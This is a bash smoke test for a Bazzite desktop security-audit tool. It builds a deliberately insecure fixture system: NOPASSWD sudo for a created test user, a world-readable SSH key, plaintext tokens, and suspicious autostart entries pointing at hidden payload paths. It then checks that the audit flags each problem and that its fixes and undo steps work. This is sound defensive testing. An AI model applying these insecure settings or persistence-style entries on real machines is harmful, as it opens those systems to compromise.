#!/usr/bin/env bash
# Smoke test: run the audit against a simulated, deliberately misconfigured
# Bazzite gaming/dev desktop and check that the expected findings appear,
# that a confirmed fix runs and records an undo step, and that a declined fix
# changes nothing.
#
# Bazzite's own tools (rpm-ostree, firewall-cmd, flatpak, systemctl, ss, ...)
# are replaced by stubs; system files come from a fixture tree (AUDIT_ROOT).
# It needs root and CREATES A TEST USER ("bdatest") - run it only in a
# throwaway container or VM:   sudo tests/smoke.sh
set -uo pipefail

HERE=$(cd "$(dirname "$0")" && pwd)
TOOL="$HERE/../bazzite-sec-audit.sh"
[[ $EUID -eq 0 ]] || { echo "run as root (in a throwaway container)"; exit 1; }
for t in script runuser useradd python3 gpg; do
    command -v "$t" >/dev/null || { echo "missing: $t"; exit 1; }
done

W=$(mktemp -d /tmp/bda-smoke.XXXXXX)
# A folder that root alone can change, every folder above it too (/tmp,
# and $W in it, is shared): fix scripts write and delete files as root
# only in such a place, so they are tested here.
RW=$(mktemp -d /var/lib/bda-smoke-rw.XXXXXX); chmod 755 "$RW"
FX="$W/root"; STUB="$W/bin"; STATE="$W/state"
mkdir -p "$FX" "$STUB" "$STATE"
chmod 755 "$W" "$STUB"
touch "$W/calls.log" "$W/kdialog.log"; chmod 666 "$W/calls.log" "$W/kdialog.log"
U=bdatest
UH=/var/home/$U
PASS=0; FAIL=0
# SIGPIPE may be ignored when this starts (a CI runner starts its steps
# like that, a systemd service too, a terminal does not), and bash cannot
# change it afterwards. The suite must pass both ways (CI runs it twice,
# see .github/workflows/ci.yml); the few checks that see the difference
# use PIPE_END: how a program ends that writes to a closed pipe (141: ended
# by the signal; 1: its write failed).
if (( (16#$(awk '/^SigIgn:/ { print $2 }' "/proc/$$/status") >> 12) & 1 )); then
    SIGPIPE_IGNORED=1; PIPE_END=1
else
    SIGPIPE_IGNORED=0; PIPE_END=141
fi
echo "SIGPIPE at the start: $( (( SIGPIPE_IGNORED )) && echo ignored || echo default)"
ok()   { PASS=$((PASS + 1)); printf '  ok   %s\n' "$1"; }
bad()  { FAIL=$((FAIL + 1)); printf '  FAIL %s\n' "$1"; }
expect() { if grep -qF -- "$2" "$1"; then ok "$3"; else bad "$3 (missing: $2)"; fi; }
reject() { if grep -qF -- "$2" "$1"; then bad "$3 (unexpected: $2)"; else ok "$3"; fi; }

# ---------------------------------------------------------------- test user
id "$U" >/dev/null 2>&1 || useradd -m -d "$UH" -u 1777 -s /bin/bash "$U"
getent group docker >/dev/null || groupadd docker
usermod -aG docker "$U"
chmod 755 "$UH"
# Leftovers of an earlier run in the same container would be read instead
# (ssh-keygen would not replace an old key, for example).
rm -rf "$UH/Documents" "$UH/evil-reports" "$UH/t6.conf" "$UH/.ssh/id_ed25519" "$UH/.ssh/id_ed25519.pub" \
    "$UH/.ssh/deploy_root" "$UH/.ssh/deploy_root.pub"
install -d -o "$U" -m 700 "$UH/.ssh" "$UH/.config" "$UH/.config/sunshine" "$UH/.config/autostart" "$UH/projects/app"
if command -v ssh-keygen >/dev/null; then
    runuser -u "$U" -- ssh-keygen -q -t ed25519 -N '' -f "$UH/.ssh/id_ed25519"
    # A key root put in the user's folder (a deploy key copied with sudo).
    ssh-keygen -q -t ed25519 -N '' -f "$UH/.ssh/deploy_root"
else
    printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA\n-----END OPENSSH PRIVATE KEY-----\n' > "$UH/.ssh/id_ed25519"
fi
chown "$U" "$UH/.ssh/id_ed25519"; chmod 644 "$UH/.ssh/id_ed25519"
printf 'https://bob:ghp_secret@github.com\n' > "$UH/.git-credentials"; chmod 600 "$UH/.git-credentials"
printf 'API_KEY=abc123\nDEBUG=1\n' > "$UH/projects/app/.env"; chmod 644 "$UH/projects/app/.env"
printf '[Daemon]\nAutolock=false\nLockOnResume=false\n' > "$UH/.config/kscreenlockerrc"
printf 'origin_web_ui_allowed = wan\nupnp = on\n' > "$UH/.config/sunshine/sunshine.conf"
printf '[Desktop Entry]\nType=Application\nExec=/tmp/.x/run.sh\n' > "$UH/.config/autostart/updater.desktop"
# A hidden payload next to a normal folder, and a normal toolchain path.
printf '[Desktop Entry]\nType=Application\nExec=%s/.local/share/.sysd/run --config %s/.config/x\n' "$UH" "$UH" > "$UH/.config/autostart/sneaky.desktop"
printf '[Desktop Entry]\nType=Application\nExec=%s/.nvm/versions/node/v20/bin/node %s/app.js\n' "$UH" "$UH" > "$UH/.config/autostart/devserver.desktop"
chown -R "$U" "$UH/.config" "$UH/projects" "$UH/.git-credentials"

# ---------------------------------------------------------------- fixture tree
mk() { mkdir -p "$(dirname "$FX$1")"; cat > "$FX$1"; }
mk /etc/os-release << 'EOF'
NAME="Bazzite"
ID=bazzite
PRETTY_NAME="Bazzite"
EOF
mk /usr/share/ublue-os/image-info.json << 'EOF'
{"image-name": "bazzite", "image-vendor": "ublue-os", "image-ref": "ostree-image-signed:docker://ghcr.io/ublue-os/bazzite",
 "image-tag": "stable", "base-image-name": "kinoite", "fedora-version": "42", "version-pretty": "Stable (F42.20251001)"}
EOF
mk /run/ostree-booted < /dev/null
mk /etc/shadow << EOF
root:!locked::0:99999:7:::
${U}:\$6\$abc\$def:20000:0:99999:7:::
EOF
mk /etc/sudoers << 'EOF'
root ALL=(ALL) ALL
%wheel ALL=(ALL) ALL
EOF
mk /etc/sudoers.d/bdatest << EOF
${U} ALL=(ALL) NOPASSWD: ALL
EOF
mk /etc/sudoers.d/ignored.conf << 'EOF'
nobody ALL=(ALL) NOPASSWD: ALL
EOF
mk /etc/sddm.conf.d/kde_settings.conf << EOF
[Autologin]
Relogin=false
Session=plasma
User=${U}
EOF
mk /etc/yum.repos.d/copr.repo << 'EOF'
[copr:example]
name=Example
baseurl=https://example.org/repo
enabled=1
gpgcheck=0

[off]
enabled=0
gpgcheck=0
EOF
mk /etc/selinux/config <<< 'SELINUX=permissive'
mk /proc/cmdline <<< 'BOOT_IMAGE=(hd0,gpt2)/vmlinuz rhgb quiet mitigations=off'
mk /sys/kernel/security/lockdown <<< '[none] integrity confidentiality'
mk /proc/sys/kernel/kexec_load_disabled <<< '0'
for kv in kernel/randomize_va_space=2 fs/protected_hardlinks=1 fs/protected_symlinks=0 fs/protected_regular=2 \
          fs/protected_fifos=1 kernel/unprivileged_bpf_disabled=2 net/ipv4/tcp_syncookies=1 \
          net/ipv4/conf/all/accept_source_route=0 net/ipv4/conf/all/route_localnet=0 \
          net/ipv4/conf/enp5s0/route_localnet=0; do
    mk "/proc/sys/${kv%=*}" <<< "${kv#*=}"
done
mkdir -p "$FX/sys/firmware/efi" "$FX/sys/devices/system/cpu/vulnerabilities"
echo "Vulnerable" > "$FX/sys/devices/system/cpu/vulnerabilities/spectre_v2"
echo "Not affected" > "$FX/sys/devices/system/cpu/vulnerabilities/meltdown"

# ---------------------------------------------------------------- stubs
stub() { cat > "$STUB/$1"; chmod 755 "$STUB/$1"; }
NOW=$(date +%s)
cat > "$W/status.json" << EOF
{"deployments": [{"booted": true, "staged": false, "timestamp": $((NOW - 40 * 86400)),
  "container-image-reference": "ostree-unverified-registry:ghcr.io/ublue-os/bazzite:stable",
  "requested-packages": ["htop", "kitty"], "requested-local-packages": [],
  "requested-base-removals": [], "requested-base-local-replacements": []}]}
EOF
stub rpm-ostree << EOF
#!/bin/bash
echo "rpm-ostree \$*" >> "$W/calls.log"
case "\$1" in
  status) cat "$W/status.json" ;;
  kargs) [[ \$# -eq 1 ]] && echo "rhgb quiet mitigations=off" ;;
esac
exit 0
EOF
stub systemctl << EOF
#!/bin/bash
echo "systemctl \$*" >> "$W/calls.log"
a="\$*"
case "\$a" in
  "is-enabled uupd.timer") echo disabled; exit 1 ;;
  "is-enabled rpm-ostreed-automatic.timer") echo disabled; exit 1 ;;
  "is-enabled sshd.service") echo enabled; exit 0 ;;
  "is-enabled firewalld.service") echo enabled; exit 0 ;;
  "is-enabled docker.service") echo enabled; exit 0 ;;
  "is-enabled "*) echo "Failed to get unit file state" >&2; exit 1 ;;
  "is-active --quiet sshd.service"|"is-active --quiet docker.service") exit 0 ;;
  "is-active "*) exit 3 ;;
  "--user -M ${U}@ is-enabled app-dev.lizardbyte.app.Sunshine.service") echo enabled; exit 0 ;;
  "--user -M ${U}@ is-enabled "*) echo disabled; exit 1 ;;
  "--user -M ${U}@ is-active --quiet app-dev.lizardbyte.app.Sunshine.service") exit 0 ;;
  "--user -M "*" is-active "*) exit 3 ;;
  show*) echo "" ;;
esac
exit 0
EOF
# The zones lib/fwreach.py reads (D-Bus, nft) and the zone fixes change
# come from a stand-in firewalld, tests/fw/busctl-stub.py: firewalld's
# recorded state (harness case Z2) with the zones of $W/fw-state.json on
# top (FedoraWorkstation as below). firewall-cmd's zone entry changes
# ([--permanent] --zone=Z --query-|--add-|--remove-port|service|protocol=)
# change that file; the nft stub writes the zone's rules from it again. It
# has no policy, so asking about bsc-block fails as firewalld does
# (INVALID_POLICY, 140); so does any command this stub does not know (2, as
# firewall-cmd for an option it does not have).
FWFX="$HERE/fw/fixtures/f45/Z2"
cat > "$W/fw-state0.json" << 'EOF'
{"default_zone": "FedoraWorkstation",
 "active_zones": {"FedoraWorkstation": {"interfaces": ["enp5s0"], "sources": []}},
 "zones": {"FedoraWorkstation": {"target": "default", "interfaces": ["enp5s0"],
   "services": ["dhcpv6-client", "samba-client", "ssh"],
   "ports": [["1025-65535", "udp"], ["1025-65535", "tcp"], ["25565", "tcp"], ["47990", "tcp"], ["47984", "tcp"]]}},
 "services": {"kdeconnect": {"ports": [["1714-1764", "tcp"], ["1714-1764", "udp"]]},
   "steam-streaming": {"ports": [["27036-27037", "tcp"], ["27031-27036", "udp"]]},
   "samba": {"ports": [["139", "tcp"], ["445", "tcp"]], "includes": ["netbios-ns"]},
   "syncthing": {"ports": [["22000", "tcp"], ["22000", "udp"], ["21027", "udp"]]}}}
EOF
cp "$W/fw-state0.json" "$W/fw-state.json"; chmod 666 "$W/fw-state.json"
stub firewall-cmd << EOF
#!/bin/bash
echo "firewall-cmd \$*" >> "$W/calls.log"
case "\$*" in
  # devzone: the stand-in zone of the port-fix blocks, not in the fixture
  "--permanent --zone=devzone --query-port=8000/tcp") exit 1 ;;
  *--zone=devzone" "*) exit 0 ;;
  # Any other zone: changed on the state; one it does not have fails as
  # firewalld does (INVALID_ZONE, 112).
  *--zone=*" --query-"*|*--zone=*" --add-"*|*--zone=*" --remove-"*)
    python3 -I "$HERE/fw/busctl-stub.py" --fwcmd "$FWFX/fwstate.json.gz" "$W/fw-state.json" "\$@"; rc=\$?
    [[ \$rc -eq 2 ]] || exit \$rc ;;
esac
case "\$*" in
  --state) echo running ;;
  --get-services) echo "dhcpv6-client mdns kdeconnect steam-streaming ssh samba syncthing" ;;
  --info-policy=*|"--permanent --info-policy="*) echo "Error: INVALID_POLICY: \${*##*=}" >&2; exit 140 ;;
  *) echo "firewall-cmd stub: no answer for \$*" >&2; exit 2 ;;
esac
exit 0
EOF
stub ss << 'EOF'
#!/bin/bash
cat << 'S'
udp   UNCONN 0 0 0.0.0.0:5353 0.0.0.0:* users:(("avahi-daemon",pid=900,fd=12))
udp   UNCONN 0 0 0.0.0.0:5355 0.0.0.0:* users:(("systemd-resolve",pid=800,fd=11))
udp   UNCONN 0 0 0.0.0.0:68 0.0.0.0:* users:(("NetworkManager",pid=700,fd=20))
tcp   LISTEN 0 4096 0.0.0.0:27036 0.0.0.0:* users:(("steam",pid=3000,fd=50))
tcp   LISTEN 0 50 *:1716 *:* users:(("kdeconnectd",pid=2000,fd=20))
tcp   LISTEN 0 511 0.0.0.0:3000 0.0.0.0:* users:(("node",pid=4000,fd=22))
tcp   LISTEN 0 511 0.0.0.0:1000 0.0.0.0:* users:(("python3",pid=4100,fd=5))
tcp   LISTEN 0 4096 0.0.0.0:5432 0.0.0.0:* users:(("docker-proxy",pid=5000,fd=4))
tcp   LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=600,fd=3))
tcp   LISTEN 0 4096 127.0.0.1:631 0.0.0.0:* users:(("cupsd",pid=650,fd=7))
tcp   LISTEN 0 4096 0.0.0.0:47990 0.0.0.0:* users:(("sunshine",pid=3500,fd=30))
tcp   LISTEN 0 4096 127.0.0.1:2375 0.0.0.0:* users:(("dockerd",pid=5100,fd=6))
tcp   LISTEN 0 4096 0.0.0.0:2376 0.0.0.0:* users:(("dockerd",pid=5100,fd=7))
S
EOF
# "ip -j addr show" is what lib/fwreach.py reads. Its answer leaves out lo.
# enp5s0's route_localnet (0) is in the fixture tree's /proc, which the
# helper reads under AUDIT_ROOT (the runner has no enp5s0: read from the
# real /proc it would be unknown, and 127.0.0.1 "may be reachable").
stub ip << 'EOF'
#!/bin/bash
if [[ "$1" == -j ]]; then
  printf '%s\n' '[{"ifindex":2,"ifname":"enp5s0","addr_info":[{"family":"inet","local":"192.168.1.50","prefixlen":24,"scope":"global"},{"family":"inet6","local":"fd00:50::50","prefixlen":64,"scope":"global"}]},' \
    '{"ifindex":3,"ifname":"docker0","addr_info":[{"family":"inet","local":"172.17.0.1","prefixlen":16,"scope":"global"}]}]'
  exit 0
fi
cat << 'I'
1: lo    inet 127.0.0.1/8 scope host lo
2: enp5s0    inet 192.168.1.50/24 brd 192.168.1.255 scope global dynamic enp5s0
3: docker0    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
I
EOF
# The firewall's live ruleset, as lib/fwreach.py reads it: a real firewalld
# 2.5 one recorded by the firewall harness (case Z2: the default zone
# FedoraWorkstation, ssh and 1025-65535 tcp and udp open, as here) with the
# zones' rules written from $W/fw-state.json, or the one named in
# $W/fw-ruleset as it is. The runner's own ruleset is never read.
stub nft << EOF
#!/bin/bash
echo "nft \$*" >> "$W/calls.log"
[[ "\$*" == "-j list ruleset" ]] || exit 1
[[ -s "$W/fw-ruleset" ]] && exec gzip -dc -- "\$(cat "$W/fw-ruleset")"
exec python3 -I "$HERE/fw/busctl-stub.py" --nft "$FWFX/fwstate.json.gz" "$W/fw-state.json" "$FWFX/ruleset.json.gz"
EOF
# busctl: firewalld's D-Bus answers from the stand-in (--system); any other
# use only logs, as before. While $W/fw-bus-dead is there, firewalld does not
# answer.
stub busctl << EOF
#!/bin/bash
if [[ "\${1:-}" != --system ]]; then echo "busctl \$*" >> "$W/calls.log"; exit 0; fi
echo "busctl \$*" >> "$W/busctl.log"
[[ ! -e "$W/fw-bus-dead" ]] || { echo "Call failed: Connection timed out" >&2; exit 1; }
exec python3 -I "$HERE/fw/busctl-stub.py" "$FWFX/fwstate.json.gz" "$W/fw-state.json" "\$@"
EOF
stub flatpak << EOF
#!/bin/bash
echo "flatpak \$*" >> "$W/calls.log"
a="\$*"
case "\$a" in
  "info dev.lizardbyte.app.Sunshine") exit 0 ;;
  info\ --system\ --show-permissions\ com.visualstudio.code) printf '[Context]\nshared=network;\nfilesystems=host;\n\n[Session Bus Policy]\norg.freedesktop.Flatpak=talk\n' ;;
  info\ --system\ --show-permissions\ net.lutris.Lutris) printf '[Context]\nfilesystems=home;\n\n[Session Bus Policy]\norg.freedesktop.Flatpak=talk\n' ;;
  info\ --system\ --show-permissions\ com.example.BusApp) printf '[Context]\nsockets=x11;session-bus;\n' ;;
  info\ --system\ --show-permissions\ *) printf '[Context]\nshared=network;\n' ;;
  "override --system --show net.lutris.Lutris") printf '[Session Bus Policy]\norg.freedesktop.Flatpak=none\n' ;;
  override\ --system\ --show\ *) ;;
  "list --system --app --columns=application") printf 'com.visualstudio.code\nnet.lutris.Lutris\norg.mozilla.firefox\ncom.example.BusApp\n' ;;
  "remote-ls --updates --system --columns=application")
    if [[ -f "$W/fp-updates" ]]; then cat "$W/fp-updates"; else printf 'org.mozilla.firefox\norg.freedesktop.Platform\n'; fi ;;
  info*) exit 1 ;;
esac
exit 0
EOF
stub systemd-detect-virt <<< $'#!/bin/bash\necho none; exit 1'
stub getenforce <<< $'#!/bin/bash\necho Permissive'
stub mokutil <<< $'#!/bin/bash\necho "SecureBoot disabled"'
stub hostnamectl <<< $'#!/bin/bash\necho desktop'
stub findmnt <<< $'#!/bin/bash\necho "/dev/nvme0n1p3[/home]"'
stub lsblk <<< $'#!/bin/bash\nprintf "part\\ndisk\\n"'
stub loginctl <<< $'#!/bin/bash\nexit 0'
stub nmcli <<< $'#!/bin/bash\ncase "$*" in *CON-UUID*) echo 1111-2222 ;; esac; exit 0'
stub fwupdmgr <<< $'#!/bin/bash\necho \'{"Devices":[{"Name":"System Firmware","Releases":[{"Version":"1.2"}]},{"Name":"SSD","Releases":[]}]}\''
stub journalctl << EOF
#!/bin/bash
echo "journalctl \$*" >> "$W/calls.log"
printf 'kernel: audit: avc:  denied { read } for pid=1\nkernel: audit: avc:  denied { open } for pid=2\nsshd: Failed password for bob\n'
EOF
stub sshd << 'EOF'
#!/bin/bash
[[ "$1" == "-T" ]] && printf 'permitrootlogin prohibit-password\npasswordauthentication yes\nkbdinteractiveauthentication no\npermitemptypasswords no\n'
exit 0
EOF
stub docker << 'EOF'
#!/bin/bash
[[ "$1" == "ps" ]] && printf 'postgres\t0.0.0.0:5432->5432/tcp, :::5432->5432/tcp\nredis\t127.0.0.1:6379->6379/tcp\n'
exit 0
EOF
# Root has no containers; the desktop user has a rootless one published on
# every interface and one on localhost only.
stub podman << 'EOF'
#!/bin/bash
[[ "$1" == "ps" && $(id -u) -ne 0 ]] && printf 'web\t0.0.0.0:8080->80/tcp, :::8080->80/tcp\nlocalonly\t127.0.0.1:9000->9000/tcp\n'
exit 0
EOF
stub ostree <<< $'#!/bin/bash\nprintf "M    passwd\\nA    sudoers.d/bdatest\\nM    ssh/sshd_config\\nA    systemd/system/miner.service\\nM    cups/cupsd.conf\\n"'
stub xdg-user-dir <<< $'#!/bin/bash\necho "$HOME/Documents"'
stub kwriteconfig6 << EOF
#!/bin/bash
echo "kwriteconfig6 \$*" >> "$W/calls.log"
EOF
for c in passwd gpasswd usermod sysctl visudo; do
    stub "$c" << EOF
#!/bin/bash
echo "$c \$*" >> "$W/calls.log"
exit 0
EOF
done


# A kdialog that answers like a person would: Yes/OK everywhere, the default
# ticks in lists, Yes/No/Cancel answers taken from a queue file, and the
# dashboard entries to open taken from another (none left: Finish). The
# tool puts the "no" answer in kdialog's Yes place when Enter must not say
# yes; the person still presses the button with the "yes" answer on it.
stub kdialog << EOF
#!/bin/bash
printf '%s\0' "\$@" >> "$W/kdialog.log"; printf '\n' >> "$W/kdialog.log"
args=("\$@")
swapped=0
for ((i = 0; i < \${#args[@]}; i++)); do
  [[ "\${args[\$i]}" == --yes-label ]] || continue
  case "\${args[\$((i + 1))]}" in No|Back|Skip|Keep|"Keep it"|"Keep the app"|"Leave it"|Cancel|"Not now"|Quit) swapped=1 ;; esac
done
for ((i = 0; i < \${#args[@]}; i++)); do
  case "\${args[\$i]}" in
    --yesno|--warningyesno) exit "\$swapped" ;;
    --msgbox|--error|--detailederror|--sorry|--passivepopup|--textbox) exit 0 ;;
    --progressbar) echo "org.kde.kdialog-4242 /ProgressDialog"; exit 0 ;;
    --getexistingdirectory) echo "\${args[\$((i + 1))]}"; exit 0 ;;
    --newpassword) echo "secret"; exit 0 ;;
    --yesnocancel|--warningyesnocancel)
      a=\$(head -n1 "$W/q/answers"); sed -i 1d "$W/q/answers"; a="\${a:-1}"
      if [[ \$swapped -eq 1 && \$a != 2 ]]; then a=\$(( 1 - a )); fi
      exit "\$a" ;;
    --menu)
      a=\$(head -n1 "$W/q/menu" 2>/dev/null); sed -i 1d "$W/q/menu" 2>/dev/null
      [[ -n "\$a" ]] || exit 1
      echo "\$a"; exit 0 ;;
    --checklist|--radiolist)
      for ((j = i + 2; j + 2 < \${#args[@]} + 1; j += 3)); do
        [[ "\${args[\$((j + 2))]}" == on ]] && echo "\${args[\$j]}"
      done
      exit 0 ;;
  esac
done
exit 0
EOF
stub xdg-open << EOF
#!/bin/bash
echo "xdg-open \$*" >> "$W/calls.log"
EOF

export AUDIT_ROOT="$FX" AUDIT_STATE_DIR="$STATE" AUDIT_TEST_PATH="$STUB" AUDIT_DESKTOP_USER="$U"
export PATH="$STUB:$PATH" NO_COLOR=1

# Terminal tests first: kdialog is put in place for test 4.
mv "$STUB/kdialog" "$W/kdialog.stub"

# ---------------------------------------------------------------- 1. report only
echo "== 1. report-only run (no terminal, no GUI)"
"$TOOL" --no-gui --no-wizard --report-only --use gaming,streaming,dev --deep --report-dir "$UH/Documents/reports" \
    < /dev/null > "$W/run1.out" 2>&1
rc=$?
[[ $rc -eq 0 ]] && ok "exit status 0" || { bad "exit status $rc"; tail -30 "$W/run1.out"; }
MD=$(ls "$UH"/Documents/reports/bazzite-security-*.md 2>/dev/null | head -n1)
HTML=$(ls "$UH"/Documents/reports/bazzite-security-*.html 2>/dev/null | head -n1)
[[ -f "$MD" && -f "$HTML" ]] && ok "Markdown and HTML reports written" || bad "reports missing"
[[ "$(stat -c %U "$MD" 2>/dev/null)" == "$U" ]] && ok "report owned by the desktop user" || bad "report owner"
reject "$MD" "undo-all.sh" "a run that changed nothing names no undo script"
expect "$MD" "System updates are installed without checking their signature" "unsigned image"
expect "$MD" "Automatic updates are turned off" "update timer off"
expect "$MD" "The system image is 40 days old" "image age"
expect "$MD" "2 package(s) layered" "layered packages"
expect "$MD" "Repository 'copr:example' installs packages without a signature check" "repo gpgcheck=0"
expect "$MD" "**Now:** [copr:example] gpgcheck=0, no gpgkey= line" "report shows the current setting"
expect "$MD" "**After the fix:** [copr:example] gpgcheck=1" "report shows the setting after the fix"
expect "$MD" "repository stops working: [copr:example] names no signing key" "report warns that the repository has no key"
reject "$MD" "Repository 'off'" "disabled repo ignored"
expect "$MD" "2 Flatpak update(s) waiting" "flatpak updates"
expect "$MD" "com.visualstudio.code: can run commands outside the sandbox" "flatpak escape"
expect "$MD" "com.example.BusApp: can run commands outside the sandbox" "flatpak session bus counts as an escape"
reject "$MD" "net.lutris.Lutris: can run" "flatpak override respected"
expect "$MD" "Firmware updates are available" "firmware"
expect "$MD" "Secure Boot is off" "secure boot"
expect "$MD" "The disk is not encrypted" "disk encryption"
expect "$MD" "CPU vulnerability protections are turned off" "mitigations=off"
expect "$MD" "Games using Easy Anti-Cheat for Linux may refuse to start: 4 kernel setting(s) missing" "anti-cheat readiness for gaming"
expect "$MD" "kernel started with: iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1; lockdown after Secure Boot is on (manual)" "with Secure Boot off, IOMMU and kexec are offered"
expect "$MD" "kernel lockdown is off, and Secure Boot is disabled" "lockdown waits for Secure Boot"
expect "$MD" "SELinux is not protecting the system (permissive)" "selinux"
expect "$MD" "fs.protected_symlinks = 0" "sysctl"
expect "$MD" "The firewall lets in far more than this PC needs" "firewall zone"
expect "$MD" "3000/tcp  node" "exposed dev server"
# An exposed line is "PORT  PROCESS (pid ...)"; a blocked one has no pid.
expect "$MD" "3000/tcp  node (pid" "an exposed listener is listed with its process ID"
reject "$MD" "1000/tcp  python3 (pid" "blocked listener not reported as exposed"
expect "$MD" "Listening but blocked by the firewall: 1000/tcp  python3" "blocked listener named in the check's note"
reject "$MD" "port(s) that nothing uses" "an unused port a wide range still opens is not offered"
expect "$MD" "LLMNR" "llmnr"
expect "$MD" "The SSH server is on, but you don't log in remotely" "ssh unused"
expect "$MD" "sudo works without a password" "sudo nopasswd"
reject "$MD" "ignored.conf" "sudoers.d files with a dot are ignored"
expect "$MD" "Automatic login is on" "autologin"
expect "$MD" "screen does not lock reliably" "screen lock"
expect "$MD" "home folder is open to other accounts" "home permissions"
expect "$MD" "readable by others" "secret permissions"
if command -v ssh-keygen >/dev/null; then
    expect "$MD" "SSH private key(s) have no passphrase" "ssh key passphrase"
    expect "$MD" "$UH/.ssh/deploy_root" "a key root owns in a home folder is still tested"
fi
expect "$MD" "Developer tools store tokens in plain text" "plaintext tokens"
expect "$MD" "can control Docker (docker group)" "docker group"
expect "$MD" "The Docker API listens on the network (port 2376)" "Docker API on the network"
reject "$MD" "2375" "loopback-only Docker API not reported"
expect "$MD" "postgres: 0.0.0.0:5432" "published container"
reject "$MD" "redis" "localhost-only container not reported"
expect "$MD" "publish ports: web: 0.0.0.0:8080" "rootless Podman container named by the containers check"
reject "$MD" "rootless container(s) are reachable" "a rootless container's port is no problem of the containers check"
reject "$MD" "localonly" "localhost-only rootless container not reported"
expect "$W/calls.log" "journalctl -b --no-pager -q _TRANSPORT=audit" "SELinux denials are also read from audit records"
expect "$MD" "2 access(es) were logged as 'would be denied'" "SELinux denials counted"
expect "$MD" "Sunshine's admin page accepts connections from the internet" "sunshine wan"
expect "$MD" "Sunshine opens ports on your router" "sunshine upnp"
expect "$MD" "Sunshine has no admin login yet" "sunshine credentials"
expect "$MD" "Autostart entries run code from suspicious places" "suspicious autostart"
awk '/^### \[HIGH\] Autostart entries run code from suspicious places/ { on = 1; next } /^### / { on = 0 } on' "$MD" > "$W/autostart-high.txt"
expect "$W/autostart-high.txt" "sneaky.desktop" "hidden payload flagged although a normal folder is in the command"
reject "$W/autostart-high.txt" "devserver.desktop" "toolchain folder (~/.nvm) not flagged"
expect "$MD" "High risk: 1 change(s) to sudo rules" "etc change to sudo rules graded high"
expect "$MD" "High risk: 1 change(s) to services, timers, scheduled jobs and startup scripts" "added service graded high"
expect "$MD" "High risk: 1 change(s) to the SSH server" "sshd change graded high"
expect "$MD" "Low risk: 1 change(s) to other settings" "printer settings graded low"
[[ $(grep -n "High risk: 1 change(s) to sudo rules" "$MD" | head -1 | cut -d: -f1) -lt $(grep -n "Low risk: 1 change(s) to other" "$MD" | head -1 | cut -d: -f1) ]] \
    && ok "high-risk /etc areas are listed first" || bad "high-risk /etc areas are not listed first"
reject "$W/run1.out" "did not complete" "no check crashed"
grep -E 'unexpected failure' "$STATE"/logs/*.log && bad "unexpected failures logged" || ok "no unexpected failures in the log"
[[ -s $(ls "$STATE"/history/findings-*.jsonl | head -n1) ]] && ok "findings history written" || bad "no history"
python3 -I -c 'import json,sys
for l in open(sys.argv[1]): json.loads(l)' "$(ls "$STATE"/history/findings-*.jsonl | head -n1)" \
    && ok "history is valid JSON lines" || bad "history JSON"
reject "$W/calls.log" "--set-default-zone" "report-only changed nothing (firewall)"
reject "$W/calls.log" "kwriteconfig6 --file" "report-only changed nothing (screen lock)"
grep -qE '^SCORE=[0-9]+$' "$STATE/last-run.conf" 2>/dev/null && ok "a full check remembers its score" || bad "no last-run.conf after a full check"

# ---------------------------------------------------------------- 2. fixes on a terminal
echo "== 2. terminal dashboard: confirm one fix, decline the next, stop"
sleep 1   # new run id
: > "$W/calls.log"; chmod 666 "$W/calls.log"
cp "$FX/etc/sudoers.d/bdatest" "$W/sudoers.before"
# Answers: dashboard entry 1 (review fixes), Enter (keep the ticks in the fix
# list), then per fix: unsigned image y, automatic updates n, sudo s(top);
# Enter after the summary, q on the dashboard.
printf '1\n\ny\nn\ns\n\nq\n' | timeout 180 script -qec "'$TOOL' --no-gui --no-wizard --fix --use gaming,streaming,dev --check image_signature,system_updates,sudo --report-dir '$UH/Documents/reports2'" /dev/null \
    > "$W/run2.out" 2>&1
expect "$W/run2.out" "Review and fix problems  —  3 can be fixed here" "dashboard offers the fixes"
expect "$W/run2.out" "✖  System image signature  —  1 high · fix available" "dashboard row per check"
expect "$W/run2.out" "Choose what to fix" "fix list shown"
expect "$W/run2.out" "[x] 1. HIGH · System updates are installed without checking their signature" "high fix ticked in the list"
expect "$W/run2.out" "→ same image and updates, signature checked" "fix list shows now → after"
expect "$W/run2.out" "[medium risk]  ⚠ Downloads: Downloads data while the fix runs; this can take several minutes. · Needs a reboot: " "fix list shows side effects and risk"
expect "$W/run2.out" "Now  image pulled without a signature check (ostree-unverified-registry)" "fix dialog shows the current setting"
expect "$W/run2.out" "Before you apply:" "fix dialog lists the side effects"
expect "$W/run2.out" "Fixes: 1 applied · 2 skipped · 0 failed" "session summary"
expect "$W/run2.out" "takes effect after a reboot" "rebase is not reported as verified"
expect "$W/calls.log" "rpm-ostree rebase ostree-image-signed:docker://ghcr.io/ublue-os/bazzite:stable" "confirmed fix ran"
reject "$W/calls.log" "systemctl enable --now uupd.timer" "declined fix did not run"
cmp -s "$W/sudoers.before" "$FX/etc/sudoers.d/bdatest" && ok "fix after 'stop' did not run" || bad "sudoers changed after stop"
UNDO=$(ls "$STATE"/undo/*/01-undo.sh 2>/dev/null | head -n1)
[[ -f "$UNDO" ]] && ok "undo step recorded" || bad "no undo step"
[[ -f "$UNDO" ]] && expect "$UNDO" "rpm-ostree rebase ostree-unverified-registry:ghcr.io/ublue-os/bazzite:stable" "undo reverses the rebase"
expect "$(ls "$UH"/Documents/reports2/*.md | head -n1)" "Fixed during this run" "report marks the fix"

# ---------------------------------------------------------------- 3. undo
echo "== 3. undo"
: > "$W/calls.log"
printf '\ny\n' | timeout 180 script -qec "'$TOOL' --no-gui --undo" /dev/null > "$W/run3.out" 2>&1
expect "$W/calls.log" "rpm-ostree rebase ostree-unverified-registry:ghcr.io/ublue-os/bazzite:stable" "undo ran"
ls "$STATE"/undo/*/01-undo.done >/dev/null 2>&1 && ok "undo step marked done" || bad "undo step not marked"

# ---------------------------------------------------------------- 4. KDE dialogs
echo "== 4. KDE wizard and fixes through kdialog"
mv "$W/kdialog.stub" "$STUB/kdialog"
sleep 1
: > "$W/calls.log"; : > "$W/kdialog.log"
# Wizard review page: change the answers once (1), then start (0).
# Dashboard: review fixes (the fix list ticks the two medium ones: firewall
# and file permissions), open the report, open the screen-lock check and
# fix it from there, then undo this run's firewall change. Yes/No/Cancel
# queue: firewall = apply (0); file permissions = apply (0); screen lock =
# skip (1); undo, newest first: file permissions = keep (1), firewall =
# undo (0).
